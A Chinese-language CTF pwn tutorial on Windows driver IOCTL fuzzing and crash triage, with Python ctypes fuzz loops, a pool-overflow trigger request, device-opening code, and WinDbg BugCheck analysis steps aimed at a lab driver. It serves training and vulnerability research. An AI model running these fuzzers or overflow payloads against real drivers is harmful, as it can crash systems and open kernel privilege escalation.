---
title: "CTF Pwn - Windows 驱动 IOCTL 模糊测试与崩溃 triage"
categories: ["pwn"]
topics:
  - "IO_STACK_LOCATION 与 CTL_CODE 解码"
  - "METHOD_BUFFERED/NEITHER 的缓冲区语义"
  - "基于 ioctlance 的枚举思路"
  - "BugCheck 代码定位根因"
signals:
  - "题目给 .sys 驱动与一个用户态调用示例"
  - "驱动注册了 \\Device\\ 名称但无符号"
  - "调用返回 STATUS_INVALID_PARAMETER 但长度不同结果不同"
  - "需要先猜出 IOCTL 码才能触发漏洞"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Pwn - Windows 驱动 IOCTL 模糊测试与崩溃 triage

> **适用版本**：Windows 10 21H2/22H2、Windows 11 23H2/24H2；WDK 10.0.22621+、WinDbg 10.0.22621；ioctlance（Python 3.10+）与 koutto/ioctlbf。32/64 位结构差异与 `_POOL_HEADER` 大小需按目标 build 实测。
> **最后更新**：2026-12-10
> **覆盖**：设备与符号链接枚举、CTL_CODE 构造、Input/Output 缓冲区语义、fuzz 脚手架、崩溃归因
> **参考**：Microsoft Learn 的 IOCTL/BugCheck/Driver Verifier 文档、OSR Developer's Blog、ReactOS 源码、ioctlance 项目

**与既有文章的分工**：`reverse-windows-driver-ioctl.md` 负责静态逆向 IRP 分发与 IOCTL 码还原；`pwn-windows-kernel.md` 负责拿到原语后的池风水与令牌窃取。本文只管动态枚举、fuzz 与崩溃归因这一段。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**信号一：附件是 .sys 加一个用户态示例**。驱动题最省事的入口是出题人自带的客户端：它里面写死了设备名、IOCTL 常量和结构体布局，反编译这一个 exe 就能拿到整套协议。先原样跑通它最后一条 `DeviceIoControl`，再用 `NtDeviceIoControlFile` 接管调用、改成可变异参数的脚本。若客户端被剥离符号，就按 `-el` 字符串和 `DeviceIoControl` 的交叉引用还原。

**信号二：驱动注册 `\Device\` 名称但没有符号**。没有 `.pdb` 时无法按函数名下断，只能从设备对象、分发函数指针和导出表倒推。`strings -el drv.sys` 先抓设备名与 `DosDevices` 链接名，再用 WinObj 看 `\GLOBAL??` 下是否真的挂了符号链接。这一步决定你能不能直接用 `CreateFileA("\\.\Name")` 打通。

**信号三：返回 STATUS_INVALID_PARAMETER，且换长度结果不同**。这几乎等价于"IOCTL 码已命中、handler 已经在跑，只是参数没过校验"，是 fuzz 最想要的中间态。用长度二分（0、1、2、4、8、0x10、0x40、0x100、0x1000、0xFFFFFFFF）找分支边界，同时观察 `Information` 返回长度的变化。若状态码换成 `STATUS_BUFFER_TOO_SMALL`，说明输出侧也有长度契约。

**信号四：必须先把 IOCTL 码猜出来**。题面只给驱动、不给客户端时，码表只能来自三处：dispatch 里的 `cmp`/跳表立即数、`DriverEntry` 注册的 `DeviceType`、以及按状态码盲扫的候选空间。盲扫成本是 `Function(0x800–0xFFF) × Method(4) × Access(4)`，先固定 `DeviceType` 能砍掉一个数量级。

**信号五：同一输入偶发蓝屏或不同机器结果不同**。这类不稳定通常来自池布局、未初始化内存或被吞掉的异常，直接 fuzz 只会得到"有时崩"。先在目标驱动上开 Driver Verifier 加 Special Pool，把静默破坏提前成即时 BugCheck，再谈复现率。

Triage 决策（按序命中即停）：
1. 有用户态客户端 → 抽常量与结构体，直接复现它最后一条 `DeviceIoControl`，确认设备可打开。
2. 设备打不开 → 查 `\GLOBAL??` 符号链接与 DACL；仍失败则用管理员/SYSTEM 上下文或 `\??\` 前缀走 `NtOpenFile`。
3. 能打开但所有码都回 `STATUS_INVALID_DEVICE_REQUEST` → 回反汇编，从 dispatch 立即数或 ioctlance 的符号执行结果取真实码。
4. 有码且回 `STATUS_INVALID_PARAMETER` → 按长度和结构体字段做边界扫描，先求"能稳定不崩"的合法输入。
5. 出现 BugCheck → 冻结变异参数，按 [核心知识点](#核心知识点) 第 5 节归因，再判断能否转第 6 节的池/栈原语。

## 核心知识点

### 1. CTL_CODE 位布局与从立即数反推 IOCTL 码

IOCTL 是 32 位整数，`CTL_CODE(DeviceType, Function, Method, Access)` 展开为 `(DeviceType << 16) | (Access << 14) | (Function << 2) | Method`。低 2 位是 Method，13..2 是 Function（厂商可用 0x800–0xFFF），15..14 是 Access，31..16 是 DeviceType（bit31 为 Common 位，私有类型 0x8000–0xFFFF 会置位）。常见 DeviceType：`0x22 FILE_DEVICE_UNKNOWN`（CTF 最常见）、`0x07 FILE_DEVICE_DISK`、`0x09 FILE_DEVICE_FILE_SYSTEM`、`0x11 FILE_DEVICE_NAMED_PIPE`、`0x39 FILE_DEVICE_KSEC`。

```python
def ctl_code(dev, func, method, access=0):
    return ((dev & 0xFFFF) << 16) | ((access & 3) << 14) | ((func & 0xFFF) << 2) | (method & 3)

def decode(code):
    return dict(dev=code >> 16, access=(code >> 14) & 3, func=(code >> 2) & 0xFFF, method=code & 3)

print(decode(0x222003))   # dev=0x22, access=0, func=0x800, method=3（NEITHER）
print(decode(0x222004))   # 同 dev/func，method=0（BUFFERED）：常见"读写成对"的题
```

反推时盯 `cmp eax, 0x222003`、`cmp dword ptr [rsp+0x20], 0x222004` 这类立即数：在 IDA 里直接搜十六进制值，或在 dispatch 的 `switch` 跳表上列出全部 case。经 `CTL_CODE` 内联优化后常量可能被拆成移位，按上式手算比对即可。

失败分支：解出的 `dev` 与设备对象 `DeviceType` 不一致时，说明该码属于另一个设备或驱动用了私有 DeviceType，别硬套 0x22。

### 2. 三种 Method 的缓冲区语义与手写调用

`METHOD_BUFFERED`（码 & 3 == 0）：I/O 管理器把输入拷进 `SystemBuffer`，输出也从同一块池缓冲拷回，`Information` 是驱动实际写出的字节数，长度分别由 `InputBufferLength`/`OutputBufferLength` 给出。`METHOD_IN_DIRECT/OUT_DIRECT`（1/2）：输入或输出被锁成 MDL，驱动经 `MdlAddress` 映射访问。`METHOD_NEITHER`（3）：`Type3InputBuffer` 与 `Irp->UserBuffer` 是原始用户地址，I/O 管理器不拷贝也不校验，驱动一旦直接解引用就是任意地址读写候选。

```python
import ctypes
from ctypes import wintypes as w
nt = ctypes.WinDLL("ntdll")
nt.NtDeviceIoControlFile.argtypes = [w.HANDLE, w.HANDLE, ctypes.c_void_p, ctypes.c_void_p,
    ctypes.POINTER(w.LARGE_INTEGER), w.ULONG, ctypes.c_void_p, w.ULONG, ctypes.c_void_p, w.ULONG]
iosb = (w.LARGE_INTEGER * 2)()                        # IO_STATUS_BLOCK
buf = ctypes.create_string_buffer(b"\x41" * 0x40)     # 输入输出共用，长度按题改
st = nt.NtDeviceIoControlFile(h, None, None, None, ctypes.byref(iosb), 0x222003, buf, 0x40, None, 0)
print(hex(st & 0xFFFFFFFF), iosb[0])                  # NTSTATUS + Information
```

这样写的好处是拿到原始 `NTSTATUS`：`0xC0000010` 是 `STATUS_INVALID_DEVICE_REQUEST`（码不对），`0xC000000D` 是 `STATUS_INVALID_PARAMETER`（码对、参数不合），这两个是枚举时最重要的分水岭。

失败分支：`NtDeviceIoControlFile` 报 `STATUS_INVALID_HANDLE` 而 `CreateFileA` 成功时，检查句柄是否用 `GENERIC_READ|GENERIC_WRITE` 打开——Access 位不满足时 I/O 管理器会直接拒绝该 IOCTL。

### 3. 设备打开：`\\.\Name` 失败后的三条退路

第一步永远是 `CreateFileA("\\\\.\\Name")`，它等价于 `\GLOBAL??\Name`，也就是 `IoCreateSymbolicLink` 建立的那条链接。失败时按序尝试：改 `\??\Name` 前缀直接走 `NtOpenFile`；改 `\GLOBAL??\Name` 绕开 DosDevices 解析差异；确认设备确实存在则用 WinObj 或 `NtQueryDirectoryObject` 枚举 `\GLOBAL??`、`\Device` 目录。设备名本身从 `strings -el drv.sys` 抓 `\Device\` 与 `DosDevices` 相邻字符串最快。

```c
HANDLE h = CreateFileA("\\\\.\\VulnDrv", GENERIC_READ | GENERIC_WRITE,
                       0, NULL, OPEN_EXISTING, 0, NULL);
if (h == INVALID_HANDLE_VALUE) {          /* 无符号链接或 DACL 拒绝 */
    UNICODE_STRING s; RtlInitUnicodeString(&s, L"\\??\\VulnDrv");
    OBJECT_ATTRIBUTES oa; InitializeObjectAttributes(&oa, &s, OBJ_CASE_INSENSITIVE, NULL, NULL);
    IO_STATUS_BLOCK iosb;
    NTSTATUS st = NtOpenFile(&h, GENERIC_READ | GENERIC_WRITE, &oa, &iosb,
                             FILE_SHARE_READ | FILE_SHARE_WRITE, 0);
}
```

注意内核看到的真实码来自 `IoGetCurrentIrpStackLocation(Irp)->Parameters.DeviceIoControl.IoControlCode`，用户态结构体传错不影响它，但长度字段会变成 `InputBufferLength`。

失败分支：两条前缀都回 `STATUS_OBJECT_NAME_NOT_FOUND` 时，驱动可能只在 `DriverEntry` 里 `IoCreateDevice` 而没建链接——用 `IoCreateSymbolicLink` 的调用点确认链接名，或趁加载瞬间用 WinObj 现场看。

### 4. fuzz 脚手架：码区间、长度与边界值

候选码空间在 `DeviceType` 固定后是 `Function 0x800–0xFFF × Method 0–3 × Access 0–3`；实扫先固定 `Access=0`、Method 依次取 0..3，并额外覆盖 `Function 0x000–0x7FF`（部分驱动会占用微软保留区）。用状态码过滤：`0xC0000010` 直接丢弃，其余全部记下来。长度取 `0、1、2、3、4、7、8、0x10、0x40、0x100、0x1000、0xFFFFFFFF`，并对齐到 4/8/0x10 各试一遍；结构体题再加字段级变异——只改长度字段、指针字段、偏移字段，其余保持合法。

```python
SIZES = [0, 1, 2, 3, 4, 7, 8, 0x10, 0x40, 0x100, 0x1000, 0xFFFFFFFF]
for func in range(0x800, 0x900):
    for method in range(4):
        code = (0x22 << 16) | (func << 2) | method
        for n in SIZES:
            real = min(n, 0x1000)                      # 只分配小缓冲，声明长度照传
            buf = ctypes.create_string_buffer(b"\x41" * real, max(real, 1))
            st = nt.NtDeviceIoControlFile(h, None, None, None, ctypes.byref(iosb), code, buf, n, None, 0)
            if (st & 0xFFFFFFFF) != 0xC0000010:
                print(hex(code), n, hex(st & 0xFFFFFFFF), iosb[0])
```

每轮只改一个维度，日志同时记 `code/length/status/Information`；崩溃后能立刻知道是哪个元组把它打死的。跑之前把 `verifier /standard /driver VulnDrv.sys` 打开，让 Special Pool 把越界立刻变成 `0xD6`/`0xC1`。

失败分支：全部码都回 `0xC0000010` 且反汇编确实有 switch 时，多半 `DeviceType` 猜错或 `Access` 位要求读写权限，用 `\GLOBAL??` 下的设备对象名反查 `DeviceType`。

### 5. 崩溃 triage：BugCheck 代码到根因

`0x3B SYSTEM_SERVICE_EXCEPTION`：系统服务里的未处理异常，最常见是空指针或坏指针，`!analyze -v` 的 `FAULTING_IP` 往往直接落在驱动 handler 里。`0x50 PAGE_FAULT_IN_NONPAGED_AREA`：非分页区页错误，典型是已释放池块或野指针被再次解引用。`0xC2 BAD_POOL_CALLER`：池请求本身非法，双释放、错误池类型、释放未分配地址都归这里。`0x19 BAD_POOL_HEADER`：池头被改，参数 1 为 `0x20/0x21/0x22` 时基本就是越界写踩到相邻块。开了 Special Pool 后还会看到 `0xD6 DRIVER_PAGE_FAULT_BEYOND_END_OF_ALLOCATION` 与 `0xC1 SPECIAL_POOL_DETECTED_MEMORY_CORRUPTION`，这两个是"越界即时暴露"的最短路径。

```text
kd> !analyze -v                 ; FAULTING_IP / STACK_TEXT / BUGCHECK 参数
kd> lmvm VulnDrv                ; 驱动基址与符号，确认崩溃落在本驱动
kd> kv                          ; 栈回溯，找 handler 与 IRP 分发
kd> !pool ffff9000`12345000     ; 池块 tag、大小、是否已释放
kd> !poolval ffff9000`12345000  ; 校验池头与前后块
kd> dt nt!_POOL_HEADER ffff9000`12345000
```

`!analyze -v` 的结论不能照抄：池破坏类 BugCheck 的"culprit"经常指错，必须用 `!poolval`/`!pool` 沿前后块核对 tag 与大小。若 `STACK_TEXT` 里只有 `nt!ExFreePool` 而没有驱动帧，说明破坏发生在更早的写操作，这时回退到"哪次变异把池写坏"的日志比对。

失败分支：`!analyze -v` 只报 `MEMORY_CORRUPTION` 而无栈时，改用池 tag 搜索、`!poolfind` 定位同 tag 块，并靠 verifier 的 `0xC1` 参数拿"被改字节的原值"。

### 6. 从可控长度到 exp：池溢出与栈 pivot 的判定

fuzz 收敛后先回答三个问题：谁控制长度、长度和分配大小谁大、越界发生在池还是栈。典型可出洞模式是"先按固定大小 `ExAllocatePoolWithTag`，再按用户长度 `RtlCopyMemory`"，此时长度字段就是溢出长度；用 `!pool` 看块大小确认分配尺寸，用相邻 tag 确认覆盖目标。若 handler 里是 `char buf[0x40]` 加 `memcpy(buf, in, len)`，则走栈溢出/pivot，重点看 `__security_cookie` 与返回地址保存位置。`METHOD_NEITHER` 未 probe 时更直接：用户指针可控就是任意读写，先改 `_EPROCESS` 令牌而不是写 shellcode。

```python
import struct
# 假设 handler 固定分配 0x40，随后按 in[4:8] 声明的长度拷贝
body = b"\x41" * 0xF8                                 # 实际 0x100 字节，与声明值相等
req  = struct.pack("<II", 0xDEADBEEF, 0x100) + body
st = nt.NtDeviceIoControlFile(h, None, None, None, ctypes.byref(iosb), 0x222003, req, len(req), None, 0)
print(hex(st & 0xFFFFFFFF), iosb[0])                  # 想看 0x19/0xC1/0xD6 对应现场
```

判定标准：`0x19` 且参数为 `0x20/0x21` 偏池溢出，`0x3B` 或栈 canary 失败偏栈溢出，`0xC1/0xD6` 说明越界已确定、方向要由 Special Pool 的页对齐关系反推。确认原语后按 `pwn-windows-kernel.md` 的池风水/令牌路线落地；若后续拆出 `pwn-windows-pool-overflow.md`，两篇按同一套 `_POOL_HEADER` 布局约定衔接。

失败分支：长度字段改了却从不崩，说明 handler 内部做了截断或二次取长度（double-fetch），改用用户态线程在拷贝窗口内改字段，或转竞态路线。

## 攻击链与解题流程

### Step 1：资产盘点与设备定位

**目的**：确认驱动有没有建符号链接、设备名与加载方式，判断能否从用户态直达。

**命令**：

    strings -el VulnDrv.sys | grep -iE "Device|DosDevices"
    dumpbin /imports VulnDrv.sys | findstr /i "ntoskrnl"   # 确认 WDM/KMDF 驱动
    # WinObj：展开 \GLOBAL?? 与 \Device，记录设备对象名与 DACL

**失败分支**：只有 `\Device\` 没有 `DosDevices` 时说明无符号链接，改走 `NtOpenFile` 的 `\??\` 或 `\Device\` 前缀，或趁加载瞬间枚举。

### Step 2：还原 IOCTL 码表

**目的**：拿到 code → handler 的映射，避免在 4096 个候选上盲扫。

**命令**：IDA 里搜 `0x2220` 前缀立即数逐个比对；或 `python3 analysis/ioctlance.py -i 0x222003 VulnDrv.sys`，让符号执行给出该码的约束与 handler 地址。

**失败分支**：ioctlance 路径爆炸或超时时，退回"立即数搜索 + 状态码盲扫"两条腿交叉验证。

### Step 3：打通最小调用

**目的**：先跑通一条合法请求得到稳定基线，再谈变异。

**命令**：用第 2 节的 ctypes 骨架加客户端反编译出的结构体，固定 `InputBufferLength`，只改结构体字段。

**失败分支**：持续 `STATUS_INVALID_PARAMETER` 时按字段逐个清零/置一排查，先试"全零结构体 + 最小长度"。

### Step 4：变异与崩溃捕获

**目的**：在 verifier 下做单维度变异，把静默破坏变成可复现的 BugCheck。

**命令**：

    verifier /standard /driver VulnDrv.sys     # 标准设置含 Special Pool，重启生效
    verifier /query                            # 确认目标驱动在验证列表里

**失败分支**：开机即崩或驱动拒绝加载时先 `verifier /reset`，再只对目标驱动开 Special Pool 单项。

### Step 5：崩溃归因与利用衔接

**目的**：把 BugCheck 参数翻译成"哪一行写坏了哪块内存"，再决定池溢出还是栈 pivot。

**命令**：`!analyze -v` → `lmvm VulnDrv` → `kv` → `!pool`/`!poolval`，按第 5 节的代码表对照参数。

**失败分支**：栈被踩到无法回溯时，用 `FAULTING_IP` 反汇编定位写操作，或靠 verifier 的 `0xC1` 参数拿被改字节。

## 常见变体与绕过

- **符号链接缺失**：驱动只 `IoCreateDevice` 不建 `IoCreateSymbolicLink`，`\\.\` 永远失败——用 `NtOpenFile` 打开 `\Device\Name`，或趁加载瞬间用 WinObj 抓对象。
- **DACL 收紧**：设备对象带 `FILE_DEVICE_SECURE_OPEN` 或显式 DACL，普通用户 `CreateFile` 被拒——提权到管理员/SYSTEM 再打通，或找同驱动暴露的其他设备接口。
- **32/64 位结构体差异**：WOW64 下 `METHOD_NEITHER` 的用户指针被截断或重打包，同一结构体在 32 位客户端里偏移不同——先用 `IsWow64Process` 确认位宽，再按位宽重建结构。
- **double-fetch**：驱动先校验再拷贝同一用户缓冲区，中间可被另一线程改写——用两个线程共享缓冲区，在 `NtDeviceIoControlFile` 返回前反复翻转长度字段。
- **IOCTL 码运行时拼装**：`CTL_CODE` 没内联成常量而是移位计算，静态搜不到立即数——在 `IrpSp->Parameters.DeviceIoControl.IoControlCode` 上下断点，或用 ETW/WPP 看实际值。
- **异常被吞**：驱动用 `__try/__except` 包住访问，非法指针不蓝屏只返回错误——改用 `ProbeForRead/Write` 前后的行为差异判断，或开 verifier 的 pool tracking 抓释放后访问。

## 工具与脚本模板

**模板 1：IOCTL 码解码与候选生成**。把题面给的客户端常量或反编译立即数喂进去，先确认四段字段。

    python3 - <<'EOF'
    def dec(c): return (c >> 16, (c >> 14) & 3, (c >> 2) & 0xFFF, c & 3)
    for c in (0x222003, 0x222004, 0x0022E000):
        print(hex(c), "DeviceType=%#x Access=%d Function=%#x Method=%d" % dec(c))
    EOF

`DeviceType` 取高位 16 位（含 Common 位），`Function` 取 12 位，`Method` 取低 2 位；批量生成时把 `Function` 段改成 `range(0x800, 0x900)`。

**模板 2：单维度 fuzz 与日志**。复用第 2 节的 `nt`、`h`、`iosb`，每次只改 code 或长度，输出一行 JSON 便于事后聚类。

    import itertools, json
    codes = [0x222000 | (f << 2) | m for f in range(0x800, 0x820) for m in range(4)]
    for code, n in itertools.product(codes, [0, 1, 8, 0x10, 0x40, 0x1000]):
        real = min(n, 0x1000)
        buf = ctypes.create_string_buffer(b"\x41" * real, max(real, 1))
        st = nt.NtDeviceIoControlFile(h, None, None, None, ctypes.byref(iosb), code, buf, n, None, 0)
        print(json.dumps({"code": hex(code), "len": n, "st": hex(st & 0xFFFFFFFF), "info": iosb[0]}))

参数说明：`codes` 的 `Function` 区间按题面扩大或缩小；`n` 是 `InputBufferLength`，与 `create_string_buffer` 的实际长度分开传，才能测出"声明长度与实际不符"的路径。

**模板 3：WinDbg 崩溃归档**。每次蓝屏后自动跑一遍，把 `FAULTING_IP`、栈与 verifier 状态落到同一个日志。

    .logopen /t c:\fuzz\crash.log
    !analyze -v
    lmvm VulnDrv
    kv
    !verifier
    .logclose

`lmvm` 必须先裁掉无关模块，否则 `!analyze -v` 的模块归因会被同名驱动干扰；`!verifier` 只在开了 Driver Verifier 的机器上有输出。

## 易错点与验证

| 易错点 | 现象 | 纠正 |
|---|---|---|
| 只看 `DeviceIoControl` 的 BOOL 返回值 | 所有失败都归一成 `ERROR_INVALID_PARAMETER`(87) | 改用 `NtDeviceIoControlFile` 拿原始 NTSTATUS 与 `Information` |
| 把 `0x22` 当万能 DeviceType | 盲扫全是 `STATUS_INVALID_DEVICE_REQUEST` | 从 dispatch 的 `cmp` 立即数或设备对象反查真实 DeviceType |
| 用 `sizeof(指针)` 当输入长度 | 结构体被截断，稳定回 `STATUS_INVALID_PARAMETER` | 打印 `ctypes.sizeof(Struct)` 与 C 侧 `sizeof` 对齐核对 |
| 输出缓冲给 0 长度 | 驱动回 `STATUS_BUFFER_TOO_SMALL`，误判为不可达 | 按 `Information` 或协议给足 `OutputBufferLength` 再试 |
| `METHOD_NEITHER` 下跨线程调用 | 崩溃在无关上下文，栈里看不到用户进程 | 保持同一线程同步调用，别用线程池并发打同一句柄 |
| 未开 verifier 直接 fuzz | 静默池破坏，几分钟后才 0x19，无法归因 | `verifier /standard /driver X.sys` 后重启复现 |

验证里程碑：设备可打开 → 至少一个码回 `STATUS_INVALID_PARAMETER` 而非 `INVALID_DEVICE_REQUEST` → 长度边界可稳定复现 → 崩溃元组可重复 → `!analyze -v` 的 `FAULTING_IP` 落在目标驱动内。

## 进阶方向

- 复现 ioctlance 的路线：对 dispatch 做符号执行求 `IoControlCode` 约束，再对 handler 做污点分析，自动产出码表与"用户长度直达拷贝"的候选点。
- 崩溃去重：按 `BUGCHECK` 代码加参数、`FAULTING_IP` 聚类，避免同一漏洞的不同长度被算成多个 finding。
- 用 TTD（Time Travel Debugging）录制蓝屏前几百条指令，回看最后一次合法写与第一次越界写的分界。
- 把攻击面扩到 `IRP_MJ_READ/WRITE`、`FastIo` 与 `IRP_MJ_INTERNAL_DEVICE_CONTROL`：不少驱动在这几条路径复用同一套长度校验，IOCTL 修了别处没修。
- 关注 `IO_STACK_LOCATION` 与 `IRP` 的并发语义：同一句柄多线程并发发同一码，常能打开 double-fetch 或 UAF 窗口。

## 参考来源

1. [Microsoft Learn — Defining I/O control codes](https://learn.microsoft.com/en-us/windows-hardware/drivers/kernel/defining-i-o-control-codes) — 访问于 2026-12-10
2. [Microsoft Learn — Bug Check 0x19: BAD_POOL_HEADER](https://learn.microsoft.com/en-us/windows-hardware/drivers/debugger/bug-check-0x19--bad-pool-header) — 访问于 2026-12-10
3. [Microsoft Learn — Driver Verifier](https://learn.microsoft.com/en-us/windows-hardware/drivers/devtest/driver-verifier) — 访问于 2026-12-10
4. [OSR — Developer's Blog](https://www.osr.com/blog/) — 访问于 2026-12-10
5. [ReactOS 源码 — dll/ntdll](https://github.com/reactos/reactos/tree/master/dll/ntdll) — 访问于 2026-12-10
6. [zeze-zeze/ioctlance](https://github.com/zeze-zeze/ioctlance) — 访问于 2026-12-10
